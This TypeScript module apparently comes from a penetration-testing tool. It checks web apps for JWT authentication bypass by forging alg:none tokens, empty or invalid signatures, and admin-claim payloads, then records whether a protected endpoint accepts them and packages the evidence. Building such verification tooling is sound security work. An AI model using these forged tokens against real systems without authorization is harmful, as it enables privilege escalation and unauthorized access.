import type { BrowserEngine } from "../engine"
import type { VerificationScenario, VerifierResult, EvidencePackage } from "../types"
import { Confidence } from "../../shared/types"
import type { EvidenceCollector } from "../../evidence/collector"
import { packageProvenance, resolveTargetUrl } from "../../evidence/custody"
import { randomUUID, createHash } from "crypto"
import { tmpdir } from "os"
import { join } from "path"
import { existsSync, mkdirSync, rmSync, readdirSync } from "fs"

/**
 * JWT Verifier — tests for JWT authentication bypass vulnerabilities.
 *
 * Strategy:
 * 1. Extract or generate a JWT for the target application
 * 2. Swap the JWT algorithm to "none"
 * 3. Tampers with the payload (e.g., escalate privileges)
 * 4. Confirm the server accepts the tampered token
 */
export class JWTVerifier implements VerificationScenario {
  name = "jwt"
  description = "JWT Authentication Bypass — tests algorithm none, payload tampering, and signature bypass"

  private logs: string[] = []
  private jwtBypassable = false
  private noneAlgorithmAccepted = false
  private payloadTamperSucceeded = false
  private capturedScreenshots: { data: Buffer; label: string }[] = []
  private capturedResponses: string[] = []
  private capturedRequests: string[] = []
  private harDir: string | null = null
  private videoDir: string | null = null
  private testResults: { test: string; status: number; bodyPreview: string; passed: boolean }[] = []

  // Common admin/privileged claims to inject
  // Exposed as public so createTamperedTokens() can access it from the
  // same-class lexical scope (TypeScript strict mode restriction).
  static readonly PRIVILEGE_CLAIMS = [
    { role: "admin" },
    { role: "administrator" },
    { role: "superuser" },
    { admin: true },
    { isAdmin: true },
    { is_superuser: true },
    { privileges: ["admin"] },
    { groups: ["administrators"] },
  ]

  constructor(
    private engine: BrowserEngine,
    private targetUrl: string,
    private protectedEndpoint: string,  // Endpoint requiring JWT auth
    private originalToken?: string,     // Original JWT if available from findings
    private collector?: EvidenceCollector,
    private engagementId?: string,
    private findingId?: string,
  ) {}

  async setup(): Promise<void> {
    await this.engine.launch()
    this.harDir = join(tmpdir(), `argus-har-${Date.now()}-${Math.random().toString(36).slice(2, 8)}`)
    mkdirSync(this.harDir, { recursive: true })
    this.videoDir = join(tmpdir(), `argus-video-${Date.now()}-${Math.random().toString(36).slice(2, 8)}`)
    mkdirSync(this.videoDir, { recursive: true })
    this.logs.push(`JWT verifier setup complete — target: ${this.targetUrl}`)
  }

  async cleanup(): Promise<void> {
    await this.engine.close()
    if (this.videoDir && existsSync(this.videoDir)) {
      try { rmSync(this.videoDir, { recursive: true, force: true }) } catch { /* best-effort cleanup */ }
    }
    if (this.harDir && existsSync(this.harDir)) {
      try { rmSync(this.harDir, { recursive: true, force: true }) } catch { /* best-effort */ }
    }
  }

  async execute(): Promise<void> {
    const protectedUrl = this.protectedEndpoint.startsWith("http")
      ? this.protectedEndpoint
      : `${this.targetUrl.replace(/\/+$/, "")}/${this.protectedEndpoint.replace(/^\//, "")}`

    // Test 1: Original token (if available)
    if (this.originalToken) {
      await this.testToken(this.originalToken, "original-token", protectedUrl)
    }

    // Test 2: Algorithm "none" attacks
    await this.testToken(createNoneAlgorithmToken(), "alg-none", protectedUrl)

    // Test 3: Tampered payload with original signature
    const tamperedTokens = createTamperedTokens(this.originalToken)
    for (let i = 0; i < tamperedTokens.length; i++) {
      await this.testToken(tamperedTokens[i], `tampered-payload-${i + 1}`, protectedUrl)
    }

    // Test 4: Empty signature
    await this.testToken(createTokenWithEmptySignature(), "empty-sig", protectedUrl)

    this.logs.push(`JWT ${this.jwtBypassable ? "BYPASSABLE" : "not bypassable"} — none_alg=${this.noneAlgorithmAccepted}, tamper=${this.payloadTamperSucceeded}`)
  }

  private async testToken(token: string, testLabel: string, protectedUrl: string): Promise<void> {
    await this.engine.createContext({ harDir: this.harDir ?? undefined, captureHar: this.collector?.capturesHar ?? false, videoDir: this.videoDir ?? undefined, captureVideo: this.collector?.capturesVideo ?? false })
    const page = await this.engine.navigate(this.targetUrl)
    try {
      // Inject the JWT into localStorage (covers SPAs that read from storage)
      await page.evaluate((t) => {
        localStorage.setItem("token", t)
        localStorage.setItem("access_token", t)
        localStorage.setItem("jwt", t)
      }, token)

      // Also inject as Authorization header to test the actual backend API
      // (most real-world APIs authenticate via Authorization: Bearer header,
      //  not localStorage — this was the critical gap in the original verifier)
      await page.setExtraHTTPHeaders({
        "Authorization": `Bearer ${token}`,
      }).catch((err) => {
        this.logs.push(`Failed to set Authorization header: ${err}`)
      })

      this.capturedRequests.push(`JWT test "${testLabel}": accessing ${protectedUrl}`)

      // Try to access the protected endpoint with the tampered token
      const response = await page.goto(protectedUrl, { waitUntil: "networkidle", timeout: 15000 }).catch(() => null)
      const status = response?.status() ?? 0
      const bodyText = await page.textContent("body").catch(() => "")

      this.capturedResponses.push(`JWT test "${testLabel}": HTTP ${status}`)

      // Success = not rejected (anything except 401/403)
      const accepted = status !== 401 && status !== 403 && status > 0

      this.testResults.push({ test: testLabel, status, bodyPreview: (bodyText ?? "").slice(0, 300), passed: accepted })

      if (testLabel === "alg-none" && accepted) {
        this.noneAlgorithmAccepted = true
        this.jwtBypassable = true
        this.logs.push(`JWT bypass: "alg:none" accepted — HTTP ${status}`)
      }

      if (testLabel.startsWith("tampered-payload") && accepted) {
        this.payloadTamperSucceeded = true
        this.jwtBypassable = true
        this.logs.push(`JWT bypass: tampered payload accepted — HTTP ${status}`)
      }

      try {
        const shot = await this.engine.captureScreenshot(page)
        this.capturedScreenshots.push({ data: shot, label: `jwt-${testLabel}` })
      } catch { /* best-effort */ }
    } finally {
      await page.close()
    }
  }

  async verify(): Promise<VerifierResult> {
    const passed = this.jwtBypassable
    const successfulTests = this.testResults.filter(r => r.passed)

    const summary = passed
      ? this.noneAlgorithmAccepted
        ? `JWT bypass confirmed: algorithm "none" accepted on ${this.protectedEndpoint}`
        : `JWT bypass confirmed: ${successfulTests.length} tampered token(s) accepted on ${this.protectedEndpoint}`
      : `JWT not bypassable: All ${this.testResults.length} token manipulations rejected (401/403)`

    return {
      passed,
      confidence: passed && this.noneAlgorithmAccepted ? Confidence.HIGH
        : passed ? Confidence.MEDIUM
        : Confidence.INFORMATIONAL,
      confidenceScore: this.computeConfidence(passed),
      evidence: [],
      identity: [{ role: "attacker", context: "forged token request" }],
      summary,
    }
  }

  /**
   * Compute graded confidence score (0.0-1.0) from signal strength.
   * "alg:none" accepted = very high confidence (critical vulnerability).
   * Tampered payload accepted = high confidence.
   */
  private computeConfidence(passed: boolean): number {
    if (!passed) return 0.0
    if (this.noneAlgorithmAccepted) return 0.95
    if (this.payloadTamperSucceeded) return 0.7
    return 0.5
  }

  async collectEvidence(confidence: Confidence = Confidence.INFORMATIONAL): Promise<EvidencePackage> {
    const collectedArtifacts: import("../../evidence/types").ArtifactEntry[] = []
    let computedHash = ""
    let manifest: import("../../evidence/types").EvidenceManifest | null = null
    // Who collected this package, in which phase, against which endpoint, for
    // which finding — the chain-of-custody record travels with the evidence.
    const custody = {
      source_tool: this.name,
      phase: "verify",
      target_url: resolveTargetUrl(this.targetUrl, this.protectedEndpoint),
      parent_finding_id: this.findingId,
    }
    // The threshold governs how much is *stored*, never whether the package is
    // authenticated: signing and provenance are unconditional.
    const capture = typeof this.collector?.shouldCapture !== "function" || this.collector.shouldCapture(confidence)
    if (this.collector && this.engagementId && this.findingId && capture) {
      for (const shot of this.capturedScreenshots) {
        const entry = await this.collector.captureScreenshot(this.engagementId, this.findingId, shot.data).catch(() => null)
        if (entry) collectedArtifacts.push(entry)
      }
      for (const req of this.capturedRequests) {
        const entry = await this.collector.saveRequest(this.engagementId, this.findingId, req).catch(() => null)
        if (entry) collectedArtifacts.push(entry)
      }
      for (const res of this.capturedResponses) {
        const entry = await this.collector.saveResponse(this.engagementId, this.findingId, res).catch(() => null)
        if (entry) collectedArtifacts.push(entry)
      }
      if (this.harDir) {
        const harArtifacts = await this.collector.ingestHarFiles(this.engagementId, this.findingId, this.harDir).catch(() => [])
        collectedArtifacts.push(...harArtifacts)
      }
      if (this.videoDir && existsSync(this.videoDir)) {
        const videoFiles = readdirSync(this.videoDir).filter((file) => file.endsWith(".webm")).sort()
        for (const videoFile of videoFiles) {
          const entry = await this.collector.saveVideo(this.engagementId, this.findingId, join(this.videoDir, videoFile)).catch(() => null)
          if (entry) collectedArtifacts.push(entry)
        }
      }

    }

    if (this.collector && this.engagementId && this.findingId) {
      manifest = await this.collector.createPackage(this.engagementId, this.findingId, collectedArtifacts, custody).catch(() => null)
      if (manifest) computedHash = manifest.package_hash
    }

    if (!computedHash && collectedArtifacts.length > 0) {
      const hashInput = collectedArtifacts.map((a) => a.hash || a.path).join("")
      computedHash = createHash("sha256").update(hashInput).digest("hex")
    }

    return {
      packageId: randomUUID(),
      findingId: this.findingId ?? "",
      artifacts: collectedArtifacts.length > 0
        ? collectedArtifacts.map((a) => ({ path: a.path, type: a.type, hash: a.hash }))
        : [
            ...this.capturedScreenshots.map((s) => ({ path: `jwt-${s.label}.png`, type: "screenshot" as const })),
            ...this.capturedRequests.map((r) => ({ path: r, type: "request" as const })),
            ...this.capturedResponses.map((r) => ({ path: r, type: "response" as const })),
          ],
      packageHash: computedHash,
      createdAt: new Date().toISOString(),
      ...packageProvenance(manifest, custody),
    }
  }
}

/**
 * Create a JWT with algorithm "none" and empty signature.
 */
function createNoneAlgorithmToken(): string {
  const header = Buffer.from(JSON.stringify({ alg: "none", typ: "JWT" })).toString("base64url")
  const payload = Buffer.from(JSON.stringify({ sub: "admin", role: "admin", iat: Math.floor(Date.now() / 1000) })).toString("base64url")
  return `${header}.${payload}.`
}

/**
 * Create a JWT with empty signature.
 */
function createTokenWithEmptySignature(): string {
  const header = Buffer.from(JSON.stringify({ alg: "HS256", typ: "JWT" })).toString("base64url")
  const payload = Buffer.from(JSON.stringify({ sub: "admin", role: "admin", iat: Math.floor(Date.now() / 1000) })).toString("base64url")
  return `${header}.${payload}.`
}

/**
 * Create tampered JWT tokens by modifying the payload with various privilege claims
 * while keeping the original header and signature.
 */
function createTamperedTokens(originalToken?: string): string[] {
  const tokens: string[] = []

  for (const claims of JWTVerifier.PRIVILEGE_CLAIMS) {
    const payload = Buffer.from(JSON.stringify({ sub: "admin", ...claims, iat: Math.floor(Date.now() / 1000) })).toString("base64url")

    if (originalToken) {
      // If we have an original token, keep its header and signature
      const parts = originalToken.split(".")
      if (parts.length === 3) {
        tokens.push(`${parts[0]}.${payload}.${parts[2]}`)
      }
    }

    // Also try with "none" algorithm and tampered payload
    const headerNone = Buffer.from(JSON.stringify({ alg: "none", typ: "JWT" })).toString("base64url")
    tokens.push(`${headerNone}.${payload}.`)

    // Try with invalid signature (empty)
    const headerHS256 = Buffer.from(JSON.stringify({ alg: "HS256", typ: "JWT" })).toString("base64url")
    tokens.push(`${headerHS256}.${payload}.INVALIDSIG`)
  }

  return tokens
}
